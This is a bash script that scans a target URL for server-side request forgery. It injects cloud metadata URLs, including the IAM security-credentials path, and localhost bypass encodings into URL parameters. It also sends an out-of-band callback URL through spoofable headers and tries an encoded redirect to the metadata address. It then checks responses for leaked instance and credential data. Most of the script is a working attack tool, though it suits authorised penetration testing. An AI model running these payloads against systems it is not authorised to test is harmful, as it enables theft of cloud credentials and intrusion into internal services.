#!/usr/bin/env bash
set -euo pipefail

usage() {
    cat <<EOF
Usage: $(basename "$0") [OPTIONS] <target> <output_dir>

Test for Server-Side Request Forgery (SSRF) vulnerabilities.

Arguments:
  target       Target URL
  output_dir   Directory to store results

Options:
  -u <url>     Custom OOB callback URL (overrides interactsh/env var)
  -w <sec>     Wait time for OOB callback [default: 15]
  -H <header>  Extra header (can be specified multiple times)
  -h           Show this help message

Environment Variables:
  BURP_COLLABORATOR_URL  Burp Collaborator URL (fallback if interactsh unavailable)

Exit codes:
  0  Success
  1  General error
  3  Rate limit detected
  4  Tool crash
  5  Fatal error
EOF
    exit 1
}

CUSTOM_OOB=""
WAIT_TIME=15
EXTRA_HEADERS=()
TARGET=""
OUTPUT_DIR=""

while getopts ":u:w:H:h" opt; do
    case $opt in
        u) CUSTOM_OOB="$OPTARG" ;;
        w) WAIT_TIME="$OPTARG" ;;
        H) EXTRA_HEADERS+=("-H" "$OPTARG") ;;
        h) usage ;;
        :) echo "[ERROR] Option -$OPTARG requires an argument." >&2; exit 1 ;;
        \?) echo "[ERROR] Unknown option: -$OPTARG" >&2; exit 1 ;;
    esac
done
shift $((OPTIND - 1))

TARGET="${1:-}"
OUTPUT_DIR="${2:-}"

if [[ -z "$TARGET" || -z "$OUTPUT_DIR" ]]; then
    echo "[ERROR] target and output_dir are required." >&2
    usage
fi

# --- Tool check ---
if ! command -v curl &>/dev/null; then
    echo "[ERROR] curl is not installed or not in PATH." >&2
    exit 5
fi

if ! command -v python3 &>/dev/null; then
    echo "[ERROR] python3 is not installed or not in PATH." >&2
    exit 5
fi

mkdir -p "$OUTPUT_DIR"
RESULT_FILE="$OUTPUT_DIR/ssrf_results.json"
RESPONSES_DIR="$OUTPUT_DIR/ssrf_responses"
mkdir -p "$RESPONSES_DIR"

INTERACTSH_PID=""
INTERACTSH_LOG="$OUTPUT_DIR/interactsh_ssrf.log"
OOB_URL=""

# --- Obtain OOB callback URL ---
if [[ -n "$CUSTOM_OOB" ]]; then
    OOB_URL="$CUSTOM_OOB"
    echo "[INFO] Using custom OOB URL: $OOB_URL" >&2
elif command -v interactsh-client &>/dev/null; then
    echo "[INFO] Starting interactsh-client for OOB detection..." >&2
    interactsh-client -json > "$INTERACTSH_LOG" 2>&1 &
    INTERACTSH_PID=$!

    # Wait for interactsh to output a URL
    for i in $(seq 1 10); do
        sleep 1
        OOB_URL=$(grep -oP 'https?://[^\s"]+\.interactsh\.com[^\s"]*' "$INTERACTSH_LOG" 2>/dev/null | head -1 || true)
        if [[ -n "$OOB_URL" ]]; then
            break
        fi
    done

    if [[ -z "$OOB_URL" ]]; then
        echo "[WARN] Could not extract interactsh URL, trying env var fallback" >&2
        OOB_URL="${BURP_COLLABORATOR_URL:-}"
    fi
else
    echo "[WARN] interactsh-client not found, using env var BURP_COLLABORATOR_URL" >&2
    OOB_URL="${BURP_COLLABORATOR_URL:-}"
fi

if [[ -z "$OOB_URL" ]]; then
    echo "[WARN] No OOB URL available. Using placeholder. OOB callbacks cannot be verified." >&2
    OOB_URL="http://oob.example.com/ssrf-check"
fi

echo "[INFO] OOB callback URL: $OOB_URL" >&2

# --- Target URLs for SSRF injection ---
CLOUD_METADATA_URLS=(
    "http://169.254.169.254/latest/meta-data/"
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
    "http://metadata.google.internal/computeMetadata/v1/"
    "http://169.254.169.254/metadata/v1/"
    "http://100.100.100.200/latest/meta-data/"
)

REDIRECT_TARGETS=(
    "$OOB_URL"
    "http://169.254.169.254/"
    "http://localhost/"
    "http://127.0.0.1/"
    "http://[::1]/"
    "http://0x7f000001/"
    "http://2130706433/"
)

# --- SSRF test headers ---
SSRF_HEADERS=(
    "X-Forwarded-For"
    "X-Real-IP"
    "X-Original-URL"
    "X-Rewrite-URL"
    "X-Custom-IP-Authorization"
    "Referer"
    "True-Client-IP"
    "CF-Connecting-IP"
    "X-Originating-IP"
    "X-Remote-IP"
    "X-Remote-Addr"
    "Forwarded"
    "Client-IP"
    "Via"
    "X-Wap-Profile"
    "X-Requested-With"
)

# --- Extract URL parameters ---
URL_PARAMS=$(python3 -c "
from urllib.parse import urlparse, parse_qs
import sys
url = sys.argv[1]
parsed = urlparse(url)
params = parse_qs(parsed.query, keep_blank_values=True)
print(','.join(params.keys()))
" "$TARGET" 2>/dev/null || true)

echo "[INFO] Detected URL parameters: ${URL_PARAMS:-none}" >&2

FINDINGS=()

# --- Test 1: URL parameter injection ---
echo "[INFO] Phase 1: Testing URL parameters with SSRF payloads..." >&2
IDX=0

if [[ -n "$URL_PARAMS" ]]; then
    IFS=',' read -ra PARAMS <<< "$URL_PARAMS"
    for PARAM in "${PARAMS[@]}"; do
        for SSRF_URL in "${REDIRECT_TARGETS[@]}"; do
            IDX=$((IDX + 1))
            RESP_FILE="$RESPONSES_DIR/param_${IDX}.txt"

            TEST_URL=$(python3 -c "
from urllib.parse import urlparse, urlencode, parse_qs
import urllib.parse
url = '$TARGET'
parsed = urlparse(url)
params = parse_qs(parsed.query, keep_blank_values=True)
params['$PARAM'] = ['$SSRF_URL']
new_query = urlencode(params, doseq=True)
print(parsed._replace(query=new_query).geturl())
" 2>/dev/null || echo "${TARGET}&${PARAM}=${SSRF_URL}")

            HTTP_CODE=$(curl -s -o "$RESP_FILE" -w "%{http_code}" -m 10 \
                -L --max-redirs 3 \
                "${EXTRA_HEADERS[@]}" \
                "$TEST_URL" 2>/dev/null || echo "000")

            RESP_CONTENT=$(cat "$RESP_FILE" 2>/dev/null || true)
            CLOUD_INDICATOR=false

            # Check for cloud metadata indicators
            if echo "$RESP_CONTENT" | grep -qiE "ami-id|instance-id|security-credentials|serviceAccount|computeMetadata" 2>/dev/null; then
                CLOUD_INDICATOR=true
                echo "[CRITICAL] Cloud metadata access via parameter $PARAM!" >&2
            fi

            FINDING="{\"type\": \"url_param\", \"parameter\": \"$PARAM\", \"ssrf_url\": $(python3 -c "import json; print(json.dumps('$SSRF_URL'))"), \"http_code\": \"$HTTP_CODE\", \"cloud_metadata_exposed\": $CLOUD_INDICATOR, \"resp_file\": \"$RESP_FILE\"}"
            FINDINGS+=("$FINDING")
        done
    done
fi

# --- Test 2: Header injection ---
echo "[INFO] Phase 2: Testing SSRF via headers..." >&2
for HDR in "${SSRF_HEADERS[@]}"; do
    IDX=$((IDX + 1))
    RESP_FILE="$RESPONSES_DIR/hdr_${IDX}.txt"

    HTTP_CODE=$(curl -s -o "$RESP_FILE" -w "%{http_code}" -m 10 \
        -H "$HDR: $OOB_URL" \
        "${EXTRA_HEADERS[@]}" \
        "$TARGET" 2>/dev/null || echo "000")

    FINDING="{\"type\": \"header_injection\", \"header\": \"$HDR\", \"value\": \"$OOB_URL\", \"http_code\": \"$HTTP_CODE\", \"resp_file\": \"$RESP_FILE\"}"
    FINDINGS+=("$FINDING")
done

# --- Test 3: Redirect chain ---
echo "[INFO] Phase 3: Testing redirect chain to metadata..." >&2
IDX=$((IDX + 1))
RESP_FILE="$RESPONSES_DIR/redirect_${IDX}.txt"
# Try URL encoded bypass
ENCODED_META=$(python3 -c "import urllib.parse; print(urllib.parse.quote('http://169.254.169.254/'))" 2>/dev/null || true)
HTTP_CODE=$(curl -s -o "$RESP_FILE" -w "%{http_code}" -m 10 \
    -L --max-redirs 10 \
    "${EXTRA_HEADERS[@]}" \
    "${TARGET}?url=${ENCODED_META}" 2>/dev/null || echo "000")

FINDING="{\"type\": \"redirect_chain\", \"description\": \"URL encoded metadata via url param\", \"http_code\": \"$HTTP_CODE\", \"resp_file\": \"$RESP_FILE\"}"
FINDINGS+=("$FINDING")

# --- Wait for OOB callbacks ---
if [[ -n "$INTERACTSH_PID" ]]; then
    echo "[INFO] Waiting ${WAIT_TIME}s for OOB callbacks..." >&2
    sleep "$WAIT_TIME"

    OOB_CALLBACKS=$(grep -c '"protocol"' "$INTERACTSH_LOG" 2>/dev/null || echo 0)
    echo "[INFO] OOB callbacks received: $OOB_CALLBACKS" >&2

    kill "$INTERACTSH_PID" 2>/dev/null || true
fi

# --- Build final JSON ---
python3 - <<PYEOF > "$RESULT_FILE"
import json
import os
import re

findings_raw = r"""$(printf '%s\n' "${FINDINGS[@]}")"""
findings = []

for line in findings_raw.splitlines():
    line = line.strip()
    if line and line.startswith("{"):
        try:
            findings.append(json.loads(line))
        except json.JSONDecodeError:
            pass

cloud_exposed = [f for f in findings if f.get("cloud_metadata_exposed")]
oob_url = "$OOB_URL"

# Load interactsh callbacks
interactsh_log = "$INTERACTSH_LOG"
callbacks = []
if os.path.exists(interactsh_log):
    with open(interactsh_log) as f:
        for line in f:
            try:
                callbacks.append(json.loads(line))
            except:
                pass

output = {
    "scan_type": "ssrf",
    "target": "$TARGET",
    "oob_url": oob_url,
    "total_tests": len(findings),
    "cloud_metadata_exposed": len(cloud_exposed) > 0,
    "cloud_exposure_details": cloud_exposed,
    "oob_callbacks": len(callbacks),
    "oob_callback_details": callbacks,
    "findings": findings,
    "meta": {
        "metadata_urls_tested": $(python3 -c "import json; print(json.dumps(${CLOUD_METADATA_URLS[@]@Q}))" 2>/dev/null || echo "[]"),
        "headers_tested": $(python3 -c "import json; print(json.dumps(${SSRF_HEADERS[@]@Q}))" 2>/dev/null || echo "[]"),
        "responses_dir": "$RESPONSES_DIR"
    }
}
print(json.dumps(output, indent=2, ensure_ascii=False))
PYEOF

echo "[INFO] Results written to $RESULT_FILE" >&2
exit 0
